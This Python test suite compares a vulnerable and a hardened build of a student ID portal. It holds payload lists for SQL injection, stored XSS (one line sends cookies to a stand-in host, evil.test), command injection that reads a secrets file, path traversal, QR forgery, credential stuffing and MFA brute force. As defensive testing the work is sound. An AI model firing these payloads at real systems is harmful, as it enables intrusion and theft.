"""Fires the same attack payloads at the vulnerable and the secure build of the
RMIT Smart ID portal and reports which ones succeed. Run from the project root:

    python -m tests.attack_suite
"""
import base64
import json
import random
import re
import sqlite3
import string
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
from app import create_app
from db import DB_PATH, USERS, init_db
from security import mfa

RESULTS = []
MODES = (False, True)


def record(attack, payload, mode, exploited, note=""):
    RESULTS.append({"attack": attack, "payload": payload, "mode": mode,
                    "exploited": exploited, "note": note})


def client(secure, ip="10.0.0.5", clock=time.time):
    app = create_app(secure, clock=clock)
    app.testing = True
    c = app.test_client()
    c.environ_base["REMOTE_ADDR"] = ip
    return app, c


def login(c, username, password):
    """A real user's login: password plus the code from their authenticator app."""
    secret = next(row[4] for row in USERS if row[0] == username)
    return c.post("/login", data={"username": username, "password": password,
                                  "otp": mfa.current_code(secret)})


def student_row(sno):
    """(name, program, status) straight from the database."""
    con = sqlite3.connect(DB_PATH)
    row = con.execute("SELECT name, program, status FROM students WHERE student_no = ?",
                      (sno,)).fetchone()
    con.close()
    return row


def name(secure):
    return "secure" if secure else "vulnerable"


SQLI = ["' OR '1'='1",
        "x' OR 1=1--",
        "' UNION SELECT username, password_plain, role, id FROM users--",
        "Tran Minh Anh' --"]


def test_sqli():
    for secure in MODES:
        init_db()
        _, c = client(secure)
        login(c, "guard_01", "Gate!Saigon77")
        for p in SQLI:
            r = c.get("/admin/students/search", query_string={"name": p})
            rows = (r.get_json() or {}).get("results", [])
            leaked = len(rows) > 1 or any("password" in str(x).lower() or "admin" in str(x)
                                          for x in rows) or (p.startswith("Tran") and bool(rows))
            record("SQL injection", p, name(secure), bool(leaked),
                   f"HTTP {r.status_code}, {len(rows)} rows")
        c2 = client(secure, ip="10.0.0.9")[1]
        r = c2.post("/login", data={"username": "admin'--", "password": "x"})
        record("SQL injection", "login: admin'--", name(secure), r.status_code == 200,
               f"HTTP {r.status_code}")
        r = c.get("/admin/students/search", query_string={"name": "Le Hoang Bao"})
        record("Legitimate use", "guard searches 'Le Hoang Bao'", name(secure), None,
               f"HTTP {r.status_code}, {len((r.get_json() or {}).get('results', []))} rows")


XSS = ["<script>alert(document.cookie)</script>",
       "<img src=x onerror=alert(1)>",
       "<svg onload=fetch('//evil.test/?c='+document.cookie)>",
       "<a href=\"javascript:alert(1)\">my card photo</a>"]


def test_xss():
    for secure in MODES:
        init_db()
        _, c = client(secure)
        for p in XSS:
            c.post("/reports", data={"author": "student", "body": p})
        r = c.get("/security/dashboard")
        html = r.get_data(as_text=True)
        csp = "yes" if r.headers.get("Content-Security-Policy") else "no"
        for p in XSS:
            record("Stored XSS", p, name(secure), p in html, f"CSP: {csp}")
        r = login(c, "tran_anh", "Sunflower#2024")
        cookie = r.headers.get("Set-Cookie", "")
        record("Legitimate use", "session cookie flags", name(secure), None,
               "HttpOnly" if "HttpOnly" in cookie else "no HttpOnly")


CMDI = ["s3999001; echo PWNED #",
        "s3999001 | id #",
        "$(id)",
        "`id`",
        "nope || id #",
        "s3999001; cat data/server_secrets.txt #"]


def test_cmdi():
    for secure in MODES:
        init_db()
        _, c = client(secure)
        for p in CMDI:
            r = c.get("/cards/print", query_string={"student": p})
            out = (r.get_json() or {}).get("output", "")
            hit = any(m in out for m in ("PWNED", "uid=", "SIGNING_KEY_BACKUP"))
            record("Command injection", p, name(secure), hit, f"HTTP {r.status_code}")
        r = c.get("/cards/print", query_string={"student": "s3999001"})
        record("Legitimate use", "print card s3999001", name(secure), None,
               f"HTTP {r.status_code}, {'OK' if 'Tran Minh Anh' in str(r.get_json()) else 'fail'}")


TRAV = ["/cards/s3999001/../s3999002/photo.txt",
        "/cards/s3999001/../../server_secrets.txt",
        "/cards/s3999001/..%2f..%2fserver_secrets.txt",
        "/cards/s3999002/photo.txt"]


def test_traversal():
    for secure in MODES:
        init_db()
        app, c = client(secure)
        login(c, "tran_anh", "Sunflower#2024")
        for p in TRAV:
            r = c.get(p)
            body = r.get_data(as_text=True)
            hit = r.status_code == 200 and ("Le Hoang Bao" in body or "SIGNING_KEY" in body)
            record("Path traversal / IDOR", p, name(secure), hit, f"HTTP {r.status_code}")
        r = c.get("/qr/s3999002")
        tok = (r.get_json() or {}).get("token")
        entry = bool(tok) and c.post("/gate/verify", data={"token": tok}).get_json().get("entry")
        record("Path traversal / IDOR", "/qr/s3999002 (someone else's QR)", name(secure),
               bool(entry), f"HTTP {r.status_code}")
        r = c.get("/cards/s3999001/photo.txt")
        record("Legitimate use", "own card photo", name(secure), None, f"HTTP {r.status_code}")


def forged(token):
    body, sig = token.split(".")
    claims = json.loads(base64.urlsafe_b64decode(body + "=" * (-len(body) % 4)))
    claims["sid"] = "s3999003"
    nb = base64.urlsafe_b64encode(json.dumps(claims, sort_keys=True,
                                             separators=(",", ":")).encode()).decode().rstrip("=")
    return nb + "." + sig


def test_qr():
    for secure in MODES:
        init_db()
        T = [1_000_000.0]
        app, c = client(secure, clock=lambda: T[0])
        login(c, "tran_anh", "Sunflower#2024")
        gate = app.test_client()
        gate.environ_base["REMOTE_ADDR"] = "10.0.1.1"

        tok = c.get("/qr/s3999001").get_json()["token"]
        T[0] += 120
        ok = gate.post("/gate/verify", data={"token": tok}).get_json()["entry"]
        record("QR replay", "screenshot reused 2 minutes later", name(secure), bool(ok))

        tok = c.get("/qr/s3999001").get_json()["token"]
        T[0] += 5
        gate.post("/gate/verify", data={"token": tok})
        T[0] += 5
        ok = gate.post("/gate/verify", data={"token": tok}).get_json()["entry"]
        record("QR replay", "same QR used twice within 30 s", name(secure), bool(ok))

        r = gate.post("/gate/verify", data={"token": forged(tok)}).get_json()
        record("A1 baseline", "forged QR (student number edited)", name(secure), None,
               f"entry={r['entry']} ({r.get('reason')})")
        signer = app.extensions["signer"]
        t2 = signer.dynamic_token("s3999004", T[0]) if secure else signer.static_token("s3999004")
        r = gate.post("/gate/verify", data={"token": t2}).get_json()
        record("A1 baseline", "cancelled student's QR", name(secure), None,
               f"entry={r['entry']} ({r.get('reason')})")
        T[0] += 1
        tok = c.get("/qr/s3999001").get_json()["token"]
        r = gate.post("/gate/verify", data={"token": tok}).get_json()
        record("Legitimate use", "fresh QR at the gate", name(secure), None, f"entry={r['entry']}")


def combo_list(n=200, valid_at=150, seed=7):
    rnd = random.Random(seed)
    users = ["tran_anh", "le_bao", "guard_01", "admin"] + [f"s3999{i:03d}" for i in range(60)]
    combos = [(rnd.choice(users), "".join(rnd.choices(string.ascii_letters + string.digits, k=10)))
              for _ in range(n)]
    combos[valid_at] = ("le_bao", "password123")
    return combos


def test_stuffing():
    combos = combo_list()
    for secure in MODES:
        for distributed in (False, True):
            init_db()
            _, c = client(secure)
            success_at, blocked = None, 0
            for i, (u, p) in enumerate(combos):
                if distributed:
                    c.environ_base["REMOTE_ADDR"] = f"203.0.113.{i % 250}"
                r = c.post("/login", data={"username": u, "password": p})
                blocked += r.status_code == 429
                if r.status_code == 200 and success_at is None:
                    success_at = i + 1
            label = "200 attempts, " + ("rotating IPs" if distributed else "one IP")
            record("Credential stuffing", label, name(secure), success_at is not None,
                   f"account taken at attempt {success_at}" if success_at
                   else f"no takeover, {blocked} attempts blocked (HTTP 429)")


def test_mfa(guesses=1000):
    """The attacker already has le_bao's password (from stuffing) and now guesses
    the 6-digit authenticator code from rotating IPs."""
    rnd = random.Random(11)
    for secure in MODES:
        init_db()
        _, c = client(secure)
        success_at, blocked = None, 0
        for i in range(guesses):
            c.environ_base["REMOTE_ADDR"] = f"198.51.100.{i % 250}"
            r = c.post("/login", data={"username": "le_bao", "password": "password123",
                                       "otp": f"{rnd.randrange(10**6):06d}"})
            blocked += r.status_code == 429
            if r.status_code == 200:
                success_at = i + 1
                break
        record("MFA bypass", f"known password + {guesses} code guesses, rotating IPs",
               name(secure), success_at is not None,
               f"account taken at attempt {success_at}" if success_at
               else f"no takeover, {blocked} attempts blocked (HTTP 429)")
        r = login(client(secure, ip="10.0.0.7")[1], "le_bao", "password123")
        record("Legitimate use", "le_bao: password + authenticator code", name(secure), None,
               f"HTTP {r.status_code}")


def test_mass_assignment():
    for secure in MODES:
        init_db()
        _, c = client(secure)
        login(c, "nguyen_dung", "Graduate#2025")
        r = c.post("/profile/update", data={"name": "Dung", "status": "valid"})
        tok = c.get("/qr/s3999004").get_json()["token"]
        gate = c.post("/gate/verify", data={"token": tok}).get_json()
        record("Mass assignment", "cancelled student posts status=valid", name(secure),
               bool(gate["entry"]), f"HTTP {r.status_code}, gate entry={gate['entry']}")
        init_db()
        _, c = client(secure)
        login(c, "tran_anh", "Sunflower#2024")
        r = c.post("/profile/update", data={"name": "X", "program": "MBA"})
        program = student_row("s3999001")[1]
        record("Mass assignment", "student posts program=MBA", name(secure),
               program == "MBA", f"HTTP {r.status_code}, program now {program}")
        init_db()
        _, c = client(secure)
        login(c, "tran_anh", "Sunflower#2024")
        r = c.post("/profile/update", data={"name": "Anh Tran"})
        record("Legitimate use", "student changes own name", name(secure), None,
               f"HTTP {r.status_code}, name now {student_row('s3999001')[0]}")


def csrf_token_from_form(c):
    page = c.get("/cards/report-lost").get_data(as_text=True)
    m = re.search(r'name="csrf_token" value="([^"]+)"', page)
    return m.group(1) if m else None


def test_csrf():
    for secure in MODES:
        for label, forged in (("forged POST, no token", {}),
                              ("forged POST, wrong token", {"csrf_token": "A" * 43})):
            init_db()
            _, c = client(secure)
            login(c, "tran_anh", "Sunflower#2024")
            csrf_token_from_form(c)
            r = c.post("/cards/report-lost", data=forged)
            status = student_row("s3999001")[2]
            record("CSRF", label, name(secure), status == "cancelled",
                   f"HTTP {r.status_code}, card {status}")
        init_db()
        _, c = client(secure)
        login(c, "tran_anh", "Sunflower#2024")
        token = csrf_token_from_form(c)
        r = c.post("/cards/report-lost", data={"csrf_token": token} if token else {})
        record("Legitimate use", "student reports own card lost via the form", name(secure),
               None, f"HTTP {r.status_code}, card {student_row('s3999001')[2]}")


def test_audit():
    init_db()
    app, c = client(True)
    audit = app.extensions["audit"]
    audit.path.write_text("")
    c.post("/login", data={"username": "tran_anh", "password": "wrong"})
    login(c, "tran_anh", "Sunflower#2024")
    c.get("/qr/s3999002")
    c.get("/cards/print", query_string={"student": "x; id"})
    ok, _ = audit.verify()
    record("Audit log", "verify untouched log", "secure", None, f"intact={ok}")
    lines = audit.path.read_text().splitlines()
    edited = list(lines)
    edited[1] = json.dumps({**json.loads(lines[1]), "user": "guard_01"})
    audit.path.write_text("\n".join(edited) + "\n")
    ok, bad = audit.verify()
    record("Audit log", "edit line 2 (change user)", "secure", None,
           f"intact={ok}, tampering detected at line {bad}")
    deleted = list(lines)
    del deleted[2]
    audit.path.write_text("\n".join(deleted) + "\n")
    ok, bad = audit.verify()
    record("Audit log", "delete line 3", "secure", None,
           f"intact={ok}, tampering detected at line {bad}")


def test_overhead(n=2000):
    out = {}
    for secure in MODES:
        init_db()
        _, c = client(secure)
        login(c, "guard_01", "Gate!Saigon77")
        t = time.perf_counter()
        for _ in range(n):
            c.get("/admin/students/search", query_string={"name": "Tran Minh Anh"})
        out[name(secure)] = (time.perf_counter() - t) / n * 1000
    record("Performance", f"{n} searches, mean ms/request", "both", None,
           f"vulnerable {out['vulnerable']:.3f} ms, secure {out['secure']:.3f} ms")


if __name__ == "__main__":
    for t in (test_sqli, test_xss, test_cmdi, test_traversal, test_qr, test_stuffing,
              test_mfa, test_mass_assignment, test_csrf, test_audit, test_overhead):
        t()
    attacks = [r for r in RESULTS if r["exploited"] is not None]
    for mode in ("vulnerable", "secure"):
        sub = [r for r in attacks if r["mode"] == mode]
        print(f"{mode}: {sum(r['exploited'] for r in sub)}/{len(sub)} attacks succeeded")
    print()
    for r in RESULTS:
        flag = "-" if r["exploited"] is None else ("EXPLOITED" if r["exploited"] else "blocked")
        print(f"{r['attack']:<22} {r['mode']:<10} {flag:<10} {r['payload'][:50]:<50} {r['note']}")
    Path("tests/results.json").write_text(json.dumps(RESULTS, indent=2))
